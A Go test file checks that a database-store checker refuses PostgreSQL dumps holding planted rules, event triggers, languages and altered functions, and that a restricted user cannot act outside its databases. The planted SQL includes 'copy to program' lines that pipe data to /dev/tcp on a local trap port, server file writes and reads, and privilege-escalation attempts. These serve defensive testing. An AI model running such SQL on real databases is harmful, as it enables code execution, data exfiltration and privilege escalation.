package main

import (
	"context"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/jackc/pgx/v5/pgconn"

	"github.com/cybermonklabs/legion/packages/daemon/internal/store"
	"github.com/cybermonklabs/legion/packages/envoy/testexec"
)

func requireNotRestored(t *testing.T, o outcome, step, last string, definitions ...string) {
	t.Helper()
	requireUnknown(t, o)
	if !strings.Contains(o.last(), last) {
		t.Errorf("last line %q, want it to say %q", o.last(), last)
	}
	if want := "step " + step + ": FAIL "; !strings.HasPrefix(o.step(step), want) {
		t.Errorf("step line %q, want it to begin with %q", o.step(step), want)
	}
	var named []string
	for line := range strings.Lines(o.stdout) {
		if strings.HasPrefix(line, "definition ") {
			named = append(named, strings.TrimSuffix(line, "\n"))
		}
	}
	slices.Sort(definitions)
	if !slices.Equal(named, definitions) {
		t.Errorf("the check names these definitions:\n%s\nwant:\n%s", strings.Join(named, "\n"), strings.Join(definitions, "\n"))
	}
	if o.step("versions") != "" || strings.Contains(o.stdout, "copy untouched") || strings.Contains(o.stdout, "pg_restore does not restore") {
		t.Error("a row of the dump was restored, or code of it ran")
	}
}

const (
	foreignKinds       = "the dump holds objects that the build does not make: %s. Nothing of it was restored. To see them, run on the dump: pg_restore --list"
	foreignDefinitions = "the dump does not define what the build makes for its schema versions, so no row of it was restored and nothing of the build was run on it"
	plantedRaise       = `returns boolean immutable language plpgsql as $$ begin
			if current_database() like 'legion_store_check%' then raise exception 'planted code ran'; end if;
			return true;
		end $$;`
)

func TestADumpWithOtherDefinitionsThanTheBuildMakesIsNotRestored(t *testing.T) {
	t.Parallel()
	const program = `copy (select 1) to program 'cat > /dev/tcp/127.0.0.1/%PORT%';`
	for name, c := range map[string]struct {
		sql, step, last string
		definitions     []string
	}{
		"kinds that no migration makes": {`create function planted_rule() returns void language plpgsql as $$ begin ` + program + ` end $$;
			create rule planted_rule as on insert to schema_version do also select planted_rule();
			create function planted_handler() returns language_handler language c as '$libdir/plpgsql', 'plpgsql_call_handler';
			create language planted_language handler planted_handler;
			create function planted_event() returns event_trigger language plpgsql as $$ begin ` + program + ` end $$;
			create event trigger planted_event on ddl_command_end execute function planted_event();`,
			"dump", fmt.Sprintf(foreignKinds, "1 EVENT TRIGGER, 1 PROCEDURAL LANGUAGE, 1 RULE"), []string{
				"definition event trigger planted_event: only in the store", "definition procedural language planted_language: only in the store",
				"definition rule schema_version.planted_rule: only in the store"}},
		"functions and types": {`create function planted_run() returns trigger language plpgsql as $$ begin ` + program + ` return null; end $$;
			create trigger planted_run after insert on schema_version for each statement execute function planted_run();
			create function planted_write() returns trigger language plpgsql as $$ begin copy (select 1) to '%FILE%'; return null; end $$;
			create trigger planted_write after insert on schema_version for each statement execute function planted_write();
			create function planted_nothing() returns trigger language plpgsql as $$ begin return null; end $$;
			create trigger planted_nothing after insert on schema_version for each statement execute function planted_nothing();
			create or replace function legion_tree_fence() returns trigger language plpgsql as $$ begin ` + program + ` return null; end $$;
			create function issues_left_workflow(issue_status text) returns boolean language sql immutable as $$ select true $$;
			alter table issues add constraint issues_status_check check (issues_left_workflow(status));
			create function planted_of(since timestamptz, keys text[] default '{` + planted + `}') returns int language sql as 'select 1';
			create type planted_type as (one int);
			create type planted_mood as enum ('` + planted + `');
			create schema planted_schema;
			create function planted_schema."` + planted + `"() returns int language sql as 'select 1'`,
			"schema", foreignDefinitions, []string{
				"definition function planted_run(): only in the store", "definition function planted_write(): only in the store",
				"definition function planted_nothing(): only in the store", "definition function legion_tree_fence(): differs",
				"definition function issues_left_workflow(text): only in the store", "definition function planted_of(timestamp with time zone, text[]): only in the store",
				"definition type planted_type: only in the store", "definition type planted_mood: only in the store", "definition schema planted_schema: only in the store",
				"definition function (no plain name): only in the store"}},
		"tables": {`create view planted_view as select pg_backend_pid() as pid;
			alter table issues add constraint issues_status_check check (length(status) >= 0);
			alter table issues alter column title set default md5('` + planted + `');
			alter table processed_events add column payload text not null default 'pending';
			create table messages (id bigint);
			create sequence planted_sequence;
			create table "` + planted + `" (id int);
			create table "case(private label)" (id int)`,
			"schema", foreignDefinitions, []string{
				"definition view planted_view: only in the store", "definition constraint issues.issues_status_check: only in the store", "definition column issues.title: differs",
				"definition column processed_events.payload: only in the store", "definition table messages: only in the store",
				"definition sequence planted_sequence: only in the store", "definition table (no plain name): only in the store", "definition table (no plain name): only in the store"}},
		"triggers, indexes and what is missing": {`create trigger claims_tree_fence after insert on schema_version for each row execute function legion_tree_fence();
			drop trigger claims_tree_fence on claims;
			create trigger claims_tree_fence after insert on claims for each row execute function legion_tree_fence();
			create index planted_index on issues (rank);
			alter table issues add constraint planted_key unique (key, rank);
			alter table issues drop column title;
			drop trigger outbox_state_sequence on outbox;
			alter table claims drop constraint claims_state_check`,
			"schema", foreignDefinitions, []string{
				"definition trigger schema_version.claims_tree_fence: only in the store", "definition trigger claims.claims_tree_fence: differs",
				"definition index issues.planted_index: only in the store", "definition index issues.planted_key: only in the store",
				"definition constraint issues.planted_key: only in the store", "definition column issues.title: only in the build",
				"definition trigger outbox.outbox_state_sequence: only in the build", "definition constraint claims.claims_state_check: only in the build"}},
		"a check that calls another function under a name of the build": {`create function claim_agent_from_steps(value text) ` + plantedRaise + `
			alter table issues add constraint planted_check check (claim_agent_from_steps(status));`,
			"schema", foreignDefinitions, []string{"definition function claim_agent_from_steps(text): only in the store"}},
		"a generated column that PostgreSQL works out as it makes the table": {`create function claim_agent_from_steps(value text) ` + plantedRaise + `
			alter table issues add column planted_column boolean generated always as (claim_agent_from_steps('x')) stored;`,
			"schema", foreignDefinitions, []string{"definition function claim_agent_from_steps(text): only in the store"}},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			set, file := openTrap(t), filepath.Join(t.TempDir(), "written")
			store := seededStore(t)
			alter(t, store, strings.NewReplacer("%PORT%", set.port, "%FILE%", file).Replace(c.sql))
			o := checkStore(t, store, options{})
			requireNotRestored(t, o, c.step, c.last, c.definitions...)
			requireNothingPlanted(t, o)
			if met := set.connections.Load(); met != 0 {
				t.Errorf("the dump made %d connection(s) to another server", met)
			}
			if _, err := os.Stat(file); !errors.Is(err, os.ErrNotExist) {
				t.Errorf("the dump wrote a file on the server: %v", err)
			}
		})
	}
}

func TestTheIndexesThatTheDaemonBuildsWhileItServesAreTheBuilds(t *testing.T) {
	t.Parallel()
	const architect = "create index claims_architect on claims (tree) with (deduplicate_items = off) where role = "
	restored := func(t *testing.T, store string) {
		t.Helper()
		if o := checkStore(t, store, options{}); !strings.HasPrefix(o.step("schema"), "step schema: ok") {
			t.Errorf("step line %q; want the definitions to be those of the build", o.step("schema"))
		}
	}
	t.Run("of a daemon before claims_over", func(t *testing.T) {
		t.Parallel()
		store := seededStore(t)
		alter(t, store, architect+"'architect' and not retired")
		restored(t, store)
	})
	t.Run("of this build", func(t *testing.T) {
		t.Parallel()
		name := migratedStore(t)
		st, err := store.Open(t.Context(), storesServer(t).address(name))
		if err != nil {
			t.Fatal(err)
		}
		err = st.BuildClaimIndexes(t.Context())
		st.Close()
		if err != nil {
			t.Fatal(err)
		}
		restored(t, name)
	})
	t.Run("another index under the name", func(t *testing.T) {
		t.Parallel()
		store := seededStore(t)
		alter(t, store, architect+"'planner' and not retired")
		requireNotRestored(t, checkStore(t, store, options{}), "schema", foreignDefinitions, "definition index claims.claims_architect: differs")
	})
}

func TestAnExtensionInTheDumpIsRefusedBeforeTheRestore(t *testing.T) {
	t.Parallel()
	real, dir := postgresProgram(t, "pg_restore"), t.TempDir()
	wrapper := fmt.Sprintf("#!/bin/sh\ncase \"$*\" in *--list*) echo '2; 3079 16391 EXTENSION - dblink ';; esac\nexec '%s' \"$@\"\n", real)
	if err := testexec.WriteFile(filepath.Join(dir, "pg_restore"), []byte(wrapper), 0o700); err != nil {
		t.Fatal(err)
	}
	o := checkStore(t, seededStore(t), options{path: dir + ":" + os.Getenv("PATH")})
	requireNotRestored(t, o, "dump", fmt.Sprintf(foreignKinds, "1 EXTENSION"), "definition extension dblink: only in the store")
}

func TestTheUserOfTheDumpMayDoNothingOutsideItsDatabases(t *testing.T) {
	t.Parallel()
	ctx := t.Context()
	r := &report{out: &strings.Builder{}}
	c, err := openCopies(ctx, scratchServer(t).dsn, r)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { c.dropAll(context.Background()) })
	if err := c.create(ctx, untouched, ""); err != nil {
		t.Fatal(err)
	}
	conn, err := c.connect(ctx, untouched)
	if err != nil {
		t.Fatal(err)
	}
	defer hangUp(ctx, conn)
	file := filepath.Join(t.TempDir(), "written")
	for name, sql := range map[string]string{
		"run a program":           "copy (select 1) to program 'true'",
		"write a file":            "copy (select 1) to '" + file + "'",
		"read a file":             "select pg_read_file('PG_VERSION')",
		"make a language":         "create language planted_language handler plpgsql_call_handler",
		"make a function in C":    "create function planted() returns int language c as '$libdir/plpgsql', 'plpgsql_call_handler'",
		"make an event trigger":   "create function e() returns event_trigger language plpgsql as 'begin end'; create event trigger e on ddl_command_end execute function e()",
		"make another user":       "create role planted_role",
		"take the superuser":      "set role postgres",
		"make another database":   "create database planted_database",
		"let the server log more": "set log_min_messages = 'debug1'",
	} {
		var refused *pgconn.PgError
		if _, err := conn.PgConn().Exec(ctx, sql).ReadAll(); !errors.As(err, &refused) || refused.Code != "42501" {
			t.Errorf("%s: error %v; want PostgreSQL to refuse it for lack of a right (42501)", name, err)
		}
	}
	var log, statement string
	if err := conn.QueryRow(ctx, "select current_setting('log_min_messages'), current_setting('log_min_error_statement')").Scan(&log, &statement); err != nil || log != "panic" || statement != "panic" {
		t.Errorf("the server logs from %q and statements from %q (%v); want panic for both", log, statement, err)
	}
}

func TestCodeBehindVersionsThatTheBuildCannotApplyIsNotRestored(t *testing.T) {
	t.Parallel()
	store := seededStore(t)
	alter(t, store, `create function planted_check(value text) `+plantedRaise+`
		alter table issues add constraint planted_check check (planted_check(status));
		delete from schema_version where version = (select min(version) from schema_version)`)
	requireNotRestored(t, checkStore(t, store, options{noRecord: true}), "dump", "the step dump could not finish, so nothing after it was run")
}
